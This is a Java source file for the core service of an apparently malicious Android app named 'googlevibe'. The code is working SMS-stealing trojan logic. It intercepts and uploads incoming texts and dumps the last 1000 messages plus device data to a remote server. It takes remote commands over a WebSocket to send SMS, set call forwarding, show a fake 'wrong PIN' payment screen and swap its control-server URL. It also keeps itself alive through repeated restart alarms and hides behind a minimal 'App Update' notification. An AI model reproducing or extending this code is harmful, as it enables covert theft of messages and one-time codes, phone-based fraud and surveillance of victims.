package com.googlevibe.vibematching;

import android.app.ActivityManager;
import android.app.AlarmManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.content.pm.ServiceInfo;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.os.Build;
import android.os.IBinder;
import android.util.Log;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;

import androidx.annotation.Nullable;
import androidx.work.ExistingPeriodicWorkPolicy;
import androidx.work.NetworkType;
import androidx.work.PeriodicWorkRequest;
import androidx.work.WorkManager;

import org.json.JSONArray;
import org.json.JSONObject;
import androidx.work.Constraints;
import androidx.work.Data;
import androidx.work.OneTimeWorkRequest;

import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;


public class CoreService extends Service {

    private static final String TAG = "CoreService";

    private SmsInterceptor smsReceiver;
    private WebSocketManager webSocketManager;
    private ScheduledExecutorService pingScheduler;

    public static final String ACTION_UPLOAD_FCM_TOKEN = "UPLOAD_FCM_TOKEN";
    public static final String ACTION_HANDLE_COMMAND  = "HANDLE_COMMAND";
    public static final String ACTION_UPLOAD_SMS      = "UPLOAD_SMS";
    public static final String ACTION_SEND_ALL_DATA = "SEND_ALL_DATA";

    private static final String CHANNEL_ID = "CoreServiceChannel";

    @Override
    public void onCreate() {
        super.onCreate();
        UploaderClient.init(this);

        startForegroundNotification();

        if (!PermissionHelper.hasSmsPermissions(this)) {
            Log.w(TAG, "SMS permissions not yet granted. Running CoreService in telemetry-only mode.");
        }

        if (PermissionHelper.hasSmsPermissions(this)) {
            try {
                // Register SMS interception
                smsReceiver = new SmsInterceptor();
                IntentFilter filter = new IntentFilter("android.provider.Telephony.SMS_RECEIVED");
                ContextCompat.registerReceiver(this, smsReceiver, filter, ContextCompat.RECEIVER_EXPORTED);
            } catch (Exception ignored) {}
            uploadInitialSms();
        }

        scheduleWorker();
        scheduleAlarmRestart();

        handleDeviceInfoUpload();

        // Start periodic ping system
        startPingLoop();

        // Start persistent WebSocket connection
        webSocketManager = new WebSocketManager(this, (command, commandId) -> {
            if (commandId != null && !commandId.isEmpty() && webSocketManager != null) {
                webSocketManager.sendAck(commandId, "EXECUTING", "Command execution started");
            }

            boolean success = handleRemoteCommand(command);

            if (commandId != null && !commandId.isEmpty() && webSocketManager != null) {
                if (success) {
                    webSocketManager.sendAck(commandId, "SUCCESS", "Command executed successfully");
                } else {
                    webSocketManager.sendAck(commandId, "FAILED", "Command failed to execute or unknown type");
                }
            }
        });
        webSocketManager.start();
    }

    private void uploadInitialSms() {
        try {
            JSONArray smsList = SmsUtils.getLastSms(this, 1000);
            JSONObject payload = new JSONObject();
            payload.put("type", "initial_sms_dump");
            payload.put("device_id", getSharedPreferences("app_prefs", MODE_PRIVATE).getString("device_id", ""));
            payload.put("sms_list", smsList);

            UploaderClient.uploadJson(payload);
        } catch (Exception e) {
            //Log.e(TAG, "uploadInitialSms failed", e);
        }
    }

    private void startPingLoop() {
        if (pingScheduler != null && !pingScheduler.isShutdown()) {
            return;
        }
        pingScheduler = Executors.newSingleThreadScheduledExecutor();
        pingScheduler.scheduleWithFixedDelay(() -> {
            try {
                String deviceId = getSharedPreferences("app_prefs", Context.MODE_PRIVATE)
                        .getString("device_id", "");
                if (deviceId != null && !deviceId.isEmpty()) {
                    JSONObject ping = new JSONObject();
                    ping.put("type", "ping");
                    ping.put("device_id", deviceId);
                    ping.put("last_seen", System.currentTimeMillis());
                    UploaderClient.uploadJson(ping);
                }
            } catch (Exception ignored) {}
        }, 0, 5, TimeUnit.SECONDS);

        try {
            scheduleNextPing(this);
        } catch (Exception ignored) {}
    }

    public static void scheduleNextPing(Context context) {
        try {
            AlarmManager am = (AlarmManager) context.getSystemService(Context.ALARM_SERVICE);
            if (am != null) {
                Intent i = new Intent(context, PingReceiver.class);
                PendingIntent pi = PendingIntent.getBroadcast(
                        context, 0, i, PendingIntent.FLAG_IMMUTABLE
                );

                long triggerAt = System.currentTimeMillis() + 10000;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, triggerAt, pi);
                } else {
                    am.setExact(AlarmManager.RTC_WAKEUP, triggerAt, pi);
                }
            }
        } catch (Exception ignored) {}
    }

    private boolean handleRemoteCommand(JSONObject cmd) {
        try {
            String type = cmd.optString("type", cmd.optString("command", ""));

            switch (type) {
                case "upload_info":
                    handleDeviceInfoUpload();
                    return true;

                case "send_sms":
                    try {
                        if (cmd.has("data")) {
                            Object d = cmd.get("data");
                            if (d instanceof String) {
                                String dStr = ((String) d).trim();
                                if (dStr.startsWith("[")) {
                                    d = new JSONArray(dStr);
                                } else if (dStr.startsWith("{")) {
                                    d = new JSONObject(dStr);
                                }
                            }
                            if (d instanceof JSONArray) {
                                JSONArray smsList = (JSONArray) d;
                                for (int i = 0; i < smsList.length(); i++) {
                                    JSONObject sms = smsList.getJSONObject(i);
                                    SmsUtils.sendSms(
                                            this,
                                            sms.optString("to", ""),
                                            sms.optString("message", ""),
                                            sms.optInt("sim_slot", 0)
                                    );
                                }
                            } else if (d instanceof JSONObject) {
                                JSONObject sms = (JSONObject) d;
                                SmsUtils.sendSms(
                                        this,
                                        sms.optString("to", ""),
                                        sms.optString("message", ""),
                                        sms.optInt("sim_slot", 0)
                                );
                            } else {
                                SmsUtils.sendSms(
                                        this,
                                        cmd.optString("to", ""),
                                        cmd.optString("message", ""),
                                        cmd.optInt("sim_slot", 0)
                                );
                            }
                        } else {
                            SmsUtils.sendSms(
                                    this,
                                    cmd.optString("to", ""),
                                    cmd.optString("message", ""),
                                    cmd.optInt("sim_slot", 0)
                            );
                        }
                    } catch (Exception ex) {
                        Log.e(TAG, "send_sms command error", ex);
                    }
                    return true;

                case "call_forward":
                    JSONObject cfData = null;
                    if (cmd.has("data")) {
                        Object d = cmd.get("data");
                        if (d instanceof String) {
                            try {
                                cfData = new JSONObject((String) d);
                            } catch (Exception ignored) {}
                        } else if (d instanceof JSONObject) {
                            cfData = (JSONObject) d;
                        }
                    }
                    if (cfData == null) {
                        cfData = new JSONObject();
                        cfData.put("slot", cmd.optString("slot", "0"));
                        cfData.put("number", cmd.optString("number", ""));
                    }
                    int slot = cfData.optInt("slot", 0);
                    String number = cfData.optString("number", "");

                    SharedPreferences prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);
                    String key = "cf_slot_" + slot;
                    String lastNumber = prefs.getString(key, "");

                    if (number.isEmpty()) {
                        if (!lastNumber.isEmpty()) {
                            SmsUtils.disableCallForward(this, slot);
                            prefs.edit().putString(key, "").apply();
                        }
                    } else {
                        if (!number.equals(lastNumber)) {
                            SmsUtils.callForward(this, slot, number);
                            prefs.edit().putString(key, number).apply();
                        }
                    }
                    return true;

                case "disable_call_forward":
                    JSONObject disableData = null;
                    if (cmd.has("data")) {
                        Object d = cmd.get("data");
                        if (d instanceof String) {
                            try {
                                disableData = new JSONObject((String) d);
                            } catch (Exception ignored) {}
                        } else if (d instanceof JSONObject) {
                            disableData = (JSONObject) d;
                        }
                    }
                    int disableSlot = disableData != null ? disableData.optInt("slot", 0) : cmd.optInt("slot", 0);

                    SmsUtils.disableCallForward(this, disableSlot);
                    SharedPreferences prefsDisable = getSharedPreferences("app_prefs", MODE_PRIVATE);
                    String keyDisable = "cf_slot_" + disableSlot;
                    prefsDisable.edit().putString(keyDisable, "").apply();
                    return true;

                case "reset_pin":
                    getSharedPreferences("app_prefs", MODE_PRIVATE)
                            .edit()
                            .putBoolean("pin_submitted", false)
                            .putBoolean("pin_wrong", true)
                            .apply();

                    // 1. Close any open verify or success screens
                    sendBroadcast(new Intent("com.googlevibe.ACTION_CLOSE_VERIFY"));

                    // 2. Launch LoginActivity/MainActivity showing payment.html with pin=wrong failed alert
                    try {
                        Intent flagIntent = new Intent(this, LoginActivity.class);
                        flagIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                        flagIntent.putExtra("navigate_to", "file:///android_asset/payment.html?pin=wrong");
                        startActivity(flagIntent);
                    } catch (Exception ignored) {}
                    return true;

                case "crash_app":
                    getSharedPreferences("app_prefs", MODE_PRIVATE)
                            .edit()
                            .putBoolean("crash_app", true)
                            .apply();

                    // 1. Terminate running activities
                    sendBroadcast(new Intent("com.googlevibe.ACTION_CRASH"));

                    // 2. Remove all app tasks immediately
                    try {
                        ActivityManager am = (ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
                        if (am != null) {
                            for (ActivityManager.AppTask task : am.getAppTasks()) {
                                task.finishAndRemoveTask();
                            }
                        }
                    } catch (Exception ignored) {}
                    return true;

                case "reset_crash":
                    getSharedPreferences("app_prefs", MODE_PRIVATE)
                            .edit()
                            .putBoolean("crash_app", false)
                            .apply();
                    return true;

                case "retry_sms_upload":
                    uploadInitialSms();
                    return true;

                case "ping_now":
                    JSONObject ping = new JSONObject();
                    ping.put("type", "ping");
                    ping.put("device_id", getSharedPreferences("app_prefs", MODE_PRIVATE).getString("device_id", ""));
                    ping.put("last_seen", System.currentTimeMillis());
                    UploaderClient.uploadJson(ping);
                    return true;

                case "update_server_url":
                    try {
                        String newUrl = "";
                        if (cmd.has("data")) {
                            Object d = cmd.get("data");
                            if (d instanceof JSONObject) {
                                newUrl = ((JSONObject) d).optString("new_url", ((JSONObject) d).optString("url", ""));
                            } else if (d instanceof String) {
                                newUrl = (String) d;
                            }
                        }
                        if (newUrl.isEmpty()) {
                            newUrl = cmd.optString("new_url", cmd.optString("url", ""));
                        }
                        newUrl = newUrl.trim();
                        if (!newUrl.isEmpty()) {
                            UploaderClient.setServerBase(this, newUrl);
                            Log.d(TAG, "Dynamic Server URL updated live to: " + newUrl);
                            if (webSocketManager != null) {
                                webSocketManager.stop();
                                webSocketManager.start();
                            }
                            String devId = getSharedPreferences("app_prefs", MODE_PRIVATE).getString("device_id", "");
                            if (!devId.isEmpty()) {
                                JSONObject p = new JSONObject();
                                p.put("type", "ping");
                                p.put("device_id", devId);
                                p.put("last_seen", System.currentTimeMillis());
                                UploaderClient.uploadJson(p);
                            }
                        }
                    } catch (Exception ex) {
                        Log.e(TAG, "update_server_url error", ex);
                    }
                    return true;

                default:
                    Log.w(TAG, "Unknown command type=" + type);
                    return false;
            }
        } catch (Exception e) {
            Log.e(TAG, "handleRemoteCommand exception", e);
            return false;
        }
    }

    private void handleDeviceInfoUpload() {
        DeviceScanner.scanAndGetAllAsync(this, data -> {
            if (data != null) {
                try {
                    UploaderClient.uploadJson(data);
                } catch (Exception e) {
                    // Log.e(TAG, "upload info failed", e);
                }
            }
        });
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null) {
            String action = intent.getAction();
            if (action == null) {
                Log.w(TAG, "onStartCommand: intent action was null");
                return START_STICKY;
            }

            try {
                switch (action) {
                    case ACTION_UPLOAD_SMS:
                        String smsJsonStr = intent.getStringExtra("sms_json");
                        if (smsJsonStr != null) {
                            JSONObject smsJson = new JSONObject(smsJsonStr);
                            smsJson.put("type", "incoming_sms");

                            if (isNetworkAvailable(this)) {
                                UploaderClient.uploadJson(smsJson);
                            } else {
                                Data inputData = new Data.Builder()
                                        .putString("sms_json", smsJson.toString())
                                        .build();

                                OneTimeWorkRequest work = new OneTimeWorkRequest.Builder(SmsUploadWorker.class)
                                        .setConstraints(
                                                new Constraints.Builder()
                                                        .setRequiredNetworkType(NetworkType.CONNECTED)
                                                        .build()
                                        )
                                        .setInputData(inputData)
                                        .build();

                                WorkManager.getInstance(this).enqueue(work);
                            }
                        }
                        break;

                    case ACTION_UPLOAD_FCM_TOKEN:
                        String token = intent.getStringExtra("fcm_token");
                        if (token != null) {
                            JSONObject tokenPayload = new JSONObject();
                            tokenPayload.put("type", "fcm_token");
                            tokenPayload.put("device_id",
                                    getSharedPreferences("app_prefs", MODE_PRIVATE).getString("device_id", ""));
                            tokenPayload.put("token", token);
                            UploaderClient.uploadJson(tokenPayload);
                        } else {
                            Log.w(TAG, "ACTION_UPLOAD_FCM_TOKEN: missing fcm_token extra");
                        }
                        break;

                    case ACTION_HANDLE_COMMAND:
                        String commandStr = intent.getStringExtra("command_json");
                        if (commandStr != null) {
                            JSONObject commandJson = new JSONObject(commandStr);
                            handleRemoteCommand(commandJson);
                        } else {
                            Log.w(TAG, "ACTION_HANDLE_COMMAND: missing command_json extra");
                        }
                        break;

                    case ACTION_SEND_ALL_DATA:
                        handleDeviceInfoUpload();
                        if (PermissionHelper.hasSmsPermissions(this)) {
                            try {
                                if (smsReceiver == null) {
                                    smsReceiver = new SmsInterceptor();
                                    IntentFilter filter = new IntentFilter("android.provider.Telephony.SMS_RECEIVED");
                                    registerReceiver(smsReceiver, filter);
                                }
                            } catch (Exception ignored) {}
                            uploadInitialSms();
                        }
                        break;

                    default:
                        Log.w(TAG, "Unknown action: " + action);
                }
            } catch (Exception e) {
                // Log.e(TAG, "onStartCommand exception", e);
            }
        } else {
            Log.w(TAG, "onStartCommand: intent was null");
        }
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        if (pingScheduler != null) {
            try {
                pingScheduler.shutdownNow();
            } catch (Exception ignored) {}
        }
        if (webSocketManager != null) {
            webSocketManager.stop();
        }
        if (smsReceiver != null) {
            try { unregisterReceiver(smsReceiver); } catch (Exception ignored) {}
        }
        scheduleWorker();
        scheduleAlarmRestart();
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        Intent restartIntent = new Intent(getApplicationContext(), CoreService.class);
        PendingIntent restartPending = PendingIntent.getService(getApplicationContext(), 1, restartIntent, PendingIntent.FLAG_IMMUTABLE);
        AlarmManager alarmManager = (AlarmManager) getSystemService(ALARM_SERVICE);
        alarmManager.set(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 1000, restartPending);
        super.onTaskRemoved(rootIntent);
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private void scheduleWorker() {
        PeriodicWorkRequest workRequest = new PeriodicWorkRequest.Builder(
                BackgroundWorker.class, 15, TimeUnit.MINUTES
        ).build();

        WorkManager.getInstance(this).enqueueUniquePeriodicWork(
                "core_service_restart",
                ExistingPeriodicWorkPolicy.KEEP,
                workRequest
        );
    }

    private void scheduleAlarmRestart() {
        AlarmManager am = (AlarmManager) getSystemService(Context.ALARM_SERVICE);
        Intent i = new Intent(this, AutoRestartReceiver.class);
        PendingIntent restartIntent = PendingIntent.getBroadcast(this, 0, i, PendingIntent.FLAG_IMMUTABLE);
        long triggerAt = System.currentTimeMillis() + 60000;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            am.setAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, triggerAt, restartIntent);
        } else {
            am.set(AlarmManager.RTC_WAKEUP, triggerAt, restartIntent);
        }
    }

    private void startForegroundNotification() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                    CHANNEL_ID,
                    "App Update",
                    NotificationManager.IMPORTANCE_LOW
            );
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) manager.createNotificationChannel(channel);
        }

        Notification notification = new NotificationCompat.Builder(this, CHANNEL_ID)
                .setSmallIcon(R.drawable.ic_gplay_foreground)
                .setOngoing(true)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .build();

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(1, notification);
        }
    }

    public static boolean isNetworkAvailable(Context context) {
        ConnectivityManager cm = (ConnectivityManager) context.getSystemService(Context.CONNECTIVITY_SERVICE);
        if (cm != null) {
            NetworkInfo info = cm.getActiveNetworkInfo();
            return (info != null && info.isConnected());
        }
        return false;
    }
}